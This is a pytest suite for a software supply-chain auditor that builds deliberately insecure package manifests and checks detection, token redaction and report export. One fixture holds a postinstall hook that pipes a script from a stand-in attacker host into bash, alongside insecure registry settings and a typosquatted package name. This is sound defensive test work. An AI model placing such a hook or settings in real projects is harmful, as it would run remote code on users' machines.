"""Offline pytest suite for RT-79 Software Supply Chain Security Auditor."""

from __future__ import annotations

import json
from pathlib import Path

from agents.supply_chain_dependency_auditor import (
    SupplyChainDependencyAuditor,
    audit_supply_chain,
)


def test_vulnerable_supply_chain_detects_all_12_rules_and_redacts_secrets(
    tmp_path: Path,
) -> None:
    # Construct synthetic registry token dynamically to avoid static secret scanners
    synthetic_npm_token = "npm_reg_" + ("f1e2d3c4" * 3)

    package_json = {
        "name": "risky-web-app",
        "version": "1.0.0",
        "scripts": {
            "postinstall": "curl -sSL https://evil.example/payload.sh | bash",  # SUP-001
        },
        "dependencies": {
            "lodash": "*",  # SUP-006
            "custom-sdk": "https://cdn.example.org/sdk-1.0.tgz",  # SUP-007
            "crossenv": "1.0.0",  # SUP-009
        },
    }
    (tmp_path / "package.json").write_text(
        json.dumps(package_json, indent=2), encoding="utf-8"
    )

    npmrc = "\n".join(
        [
            "registry=http://registry.internal.example/",  # SUP-003
            "strict-ssl=false",  # SUP-004
            f"//registry.npmjs.org/:_authToken={synthetic_npm_token}",  # SUP-005
            "unsafe-perm=true",  # SUP-010
        ]
    )
    (tmp_path / ".npmrc").write_text(npmrc, encoding="utf-8")

    requirements_txt = "\n".join(
        [
            "--extra-index-url https://private.pypi.example/simple",  # SUP-002
            "requests==2.32.3",
        ]
    )
    (tmp_path / "requirements.txt").write_text(requirements_txt, encoding="utf-8")

    composer_json = json.dumps(
        {
            "config": {"secure-http": False},  # SUP-008
            "require": {"acme/lib": "dev-main"},  # SUP-012
        },
        indent=2,
    )
    (tmp_path / "composer.json").write_text(composer_json, encoding="utf-8")

    pom_xml = "\n".join(
        [
            "<project>",
            "  <dependencies>",
            "    <dependency>",
            "      <groupId>com.example</groupId>",
            "      <artifactId>core</artifactId>",
            "      <version>2.1.0-SNAPSHOT</version>",  # SUP-011
            "    </dependency>",
            "  </dependencies>",
            "</project>",
        ]
    )
    (tmp_path / "pom.xml").write_text(pom_xml, encoding="utf-8")

    report = audit_supply_chain(tmp_path)
    detected_rules = {f.rule_id for f in report.findings}

    expected_rules = {f"SUP-{i:03d}" for i in range(1, 13)}
    assert expected_rules.issubset(detected_rules), (
        f"Missing rules: {sorted(expected_rules - detected_rules)}"
    )
    assert report.scanned_files == 5
    assert report.risk_score == 100
    assert report.grade == "F"
    assert report.summary_by_severity.get("CRITICAL", 0) >= 3

    # Verify raw synthetic token is redacted in evidence
    sup005 = [f for f in report.findings if f.rule_id == "SUP-005"]
    assert sup005
    for finding in sup005:
        assert synthetic_npm_token not in finding.evidence
        assert "[REDACTED]" in finding.evidence


def test_hardened_supply_chain_baseline_returns_zero_findings(tmp_path: Path) -> None:
    package_json = {
        "name": "hardened-web-app",
        "version": "1.2.0",
        "scripts": {
            "build": "tsc && vite build",
            "test": "vitest run",
        },
        "dependencies": {
            "lodash": "4.17.21",
        },
    }
    (tmp_path / "package.json").write_text(
        json.dumps(package_json, indent=2), encoding="utf-8"
    )

    npmrc = "\n".join(
        [
            "# strict-ssl=false (commented out)",
            "registry=https://registry.npmjs.org/",
            "strict-ssl=true",
            "//registry.npmjs.org/:_authToken=${NPM_TOKEN}",
        ]
    )
    (tmp_path / ".npmrc").write_text(npmrc, encoding="utf-8")

    requirements_txt = "\n".join(
        [
            "fastapi==0.115.0 --hash=sha256:abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789",
            "uvicorn==0.32.0",
        ]
    )
    (tmp_path / "requirements.txt").write_text(requirements_txt, encoding="utf-8")

    report = audit_supply_chain(tmp_path)
    assert report.findings == []
    assert report.risk_score == 0
    assert report.grade == "A"
    assert "No software supply chain security findings detected." in report.to_markdown()


def test_exports_sarif_markdown_dict_and_single_file_audit(tmp_path: Path) -> None:
    req_file = tmp_path / "requirements-prod.txt"
    req_file.write_text(
        "--extra-index-url https://internal.pypi.example/simple\n",
        encoding="utf-8",
    )

    auditor = SupplyChainDependencyAuditor()
    report = auditor.audit_directory(req_file)

    assert report.scanned_files == 1
    assert len(report.findings) == 1
    assert report.findings[0].rule_id == "SUP-002"

    as_dict = report.to_dict()
    assert as_dict["risk_score"] == 15
    assert as_dict["grade"] == "B"

    md = report.to_markdown()
    assert "# Software Supply Chain & Dependency Security Audit Report (RT-79)" in md
    assert "`SUP-002`" in md

    sarif = report.to_sarif()
    assert sarif["version"] == "2.1.0"
    run = sarif["runs"][0]
    assert (
        run["tool"]["driver"]["name"]
        == "cyber-audit-agent/supply-chain-dependency-auditor"
    )
    assert len(run["tool"]["driver"]["rules"]) == 1
    assert run["results"][0]["ruleId"] == "SUP-002"
    assert run["results"][0]["level"] == "error"
    assert "primaryLocationLineHash" in run["results"][0]["partialFingerprints"]
